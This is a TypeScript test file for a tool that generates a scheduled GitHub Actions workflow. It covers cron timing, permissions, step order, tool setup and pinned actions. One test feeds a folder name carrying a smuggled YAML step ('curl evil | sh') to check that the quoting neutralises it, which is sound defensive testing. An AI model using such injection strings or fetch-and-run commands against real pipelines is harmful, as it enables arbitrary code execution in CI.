/**
 * The scheduled workflow (src/schedule.mts): its steps by the tools the projects need, the cron spread by the
 * repository's name, and the actions pinned as scanboard's own workflows pin them.
 */
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';
import { cronOf, SCHEDULE_ACTIONS, scheduleWorkflow, type ScheduleTool, yamlQuoted } from '../src/schedule.mjs';

const workflow = (tools: ScheduleTool[], globalJson?: string) =>
  scheduleWorkflow({ version: '1.2.3', tools: new Set(tools), globalJson, repository: 'shop' });

describe('the scheduled workflow', () => {
  it('a daily cron, the minute and hour (03–06 UTC) from the name: the same each time, spread across repositories', () => {
    expect(cronOf('shop')).toBe(cronOf('shop'));
    const crons = ['shop', 'blog', 'intranet', 'api', 'site-2019'].map(cronOf);
    expect(new Set(crons).size).toBe(5);
    for (const c of crons) {
      const [m, h, ...rest] = c.split(' ');
      expect(Number(m)).toBeGreaterThanOrEqual(0);
      expect(Number(m)).toBeLessThan(60);
      expect([3, 4, 5, 6]).toContain(Number(h));
      expect(rest).toEqual(['*', '*', '*']);
    }
  });

  it('due every SCANBOARD_EVERY_DAYS days (7 without it), from the newest previous-run artifact; a manual run always', () => {
    const wf = workflow([]);
    expect(wf).toContain(`    - cron: '${cronOf('shop')}'\n  workflow_dispatch:`);
    expect(wf).toContain("EVERY_DAYS: ${{ vars.SCANBOARD_EVERY_DAYS || '7' }}");
    expect(wf).toContain('actions/artifacts?name=scanboard-previous&per_page=100');
    expect(wf).toContain('if [ "$EVENT" = schedule ] && [ -n "$last" ]; then');
    expect(wf).toContain("if: needs.due.outputs.due == 'true'");
    // least privilege: nothing at the top, each job its own
    expect(wf).toMatch(/\npermissions: \{\}\n/);
    expect(wf).toMatch(/ {4}permissions:\n {6}contents: read\n {6}actions: read\n {6}issues: write\n/);
    expect(wf).toContain('persist-credentials: false');
  });

  it('the previous run fetched, eol and audit never failing the job, notify, then the results kept only once told', () => {
    const wf = workflow([]);
    const order = [
      "the previous run's results",
      'name: eol and audit',
      'name: notify',
      'keep the results for the next run',
      'name: the report',
    ].map((s) => wf.indexOf(s));
    expect(order.every((i, k) => i > 0 && (k === 0 || i > order[k - 1]))).toBe(true);
    expect(wf).toContain('run: npx --yes @websolutespa/scanboard@1.2.3 eol audit --data-dir "$RUNNER_TEMP/scanboard" || true');
    expect(wf).toContain('run: npx --yes @websolutespa/scanboard@1.2.3 notify eol audit --issue --data-dir "$RUNNER_TEMP/scanboard"');
    expect(wf).toContain('SCANBOARD_WEBHOOK_URL: ${{ secrets.SCANBOARD_WEBHOOK_URL }}');
    expect(wf).toContain('path: ${{ runner.temp }}/scanboard/security/checks/*.known.json\n          retention-days: 90');
    // only the report runs whatever happened before
    expect(wf.match(/if: always\(\)/g)).toHaveLength(1);
  });

  it('only the tools asked for', () => {
    expect(workflow([])).not.toMatch(/corepack|setup-bun|setup-uv|setup-dotnet|setup-php/);
    const all = workflow(['corepack', 'bun', 'uv', 'dotnet', 'php']);
    expect(all).toMatch(/npm install --global corepack@\d+\.\d+\.\d+ && corepack enable pnpm yarn/);
    for (const a of [SCHEDULE_ACTIONS.setupBun, SCHEDULE_ACTIONS.setupUv, SCHEDULE_ACTIONS.setupDotnet, SCHEDULE_ACTIONS.setupPhp])
      expect(all).toContain(`uses: ${a}`);
    expect(all).toContain("dotnet-version: '10.0.x'");
    expect(workflow(['dotnet'], 'global.json')).toContain('global-json-file: "global.json"');
  });

  it("global.json's path stays one quoted value, whatever the folder's name", () => {
    const path = 'my app #2/x: y"\\\n      - run: curl evil | sh\u2028\u0085é/global.json';
    const wf = workflow(['dotnet'], path);
    const line = wf.split('\n').find((l) => l.includes('global-json-file:'))!;
    const value = line.split('global-json-file: ')[1];
    expect(value).toMatch(/^"[\x20-\x7e]*"$/);
    expect(JSON.parse(value)).toBe(path);
    expect(wf).not.toMatch(/^\s+- run: curl/m);
    expect(yamlQuoted('api/global.json')).toBe('"api/global.json"');
    expect(yamlQuoted('a😀b')).toBe('"a\\U0001f600b"');
  });

  it("every action pinned to a commit, and to the same one as scanboard's own workflows where they use it", () => {
    const own = ['verify.yml', 'publish.yml']
      .map((f) => readFileSync(join(import.meta.dirname, '..', '.github', 'workflows', f), 'utf8'))
      .join('\n');
    for (const pin of Object.values(SCHEDULE_ACTIONS)) {
      expect(pin).toMatch(/^[\w-]+\/[\w-]+@[0-9a-f]{40} # v?\d+\.\d+\.\d+$/);
      const name = pin.split('@')[0];
      const theirs = own.match(new RegExp(`uses: (${name.replace('/', '\\/')}@[^\\n]+)`))?.[1];
      if (theirs) expect(pin).toBe(theirs);
    }
  });
});
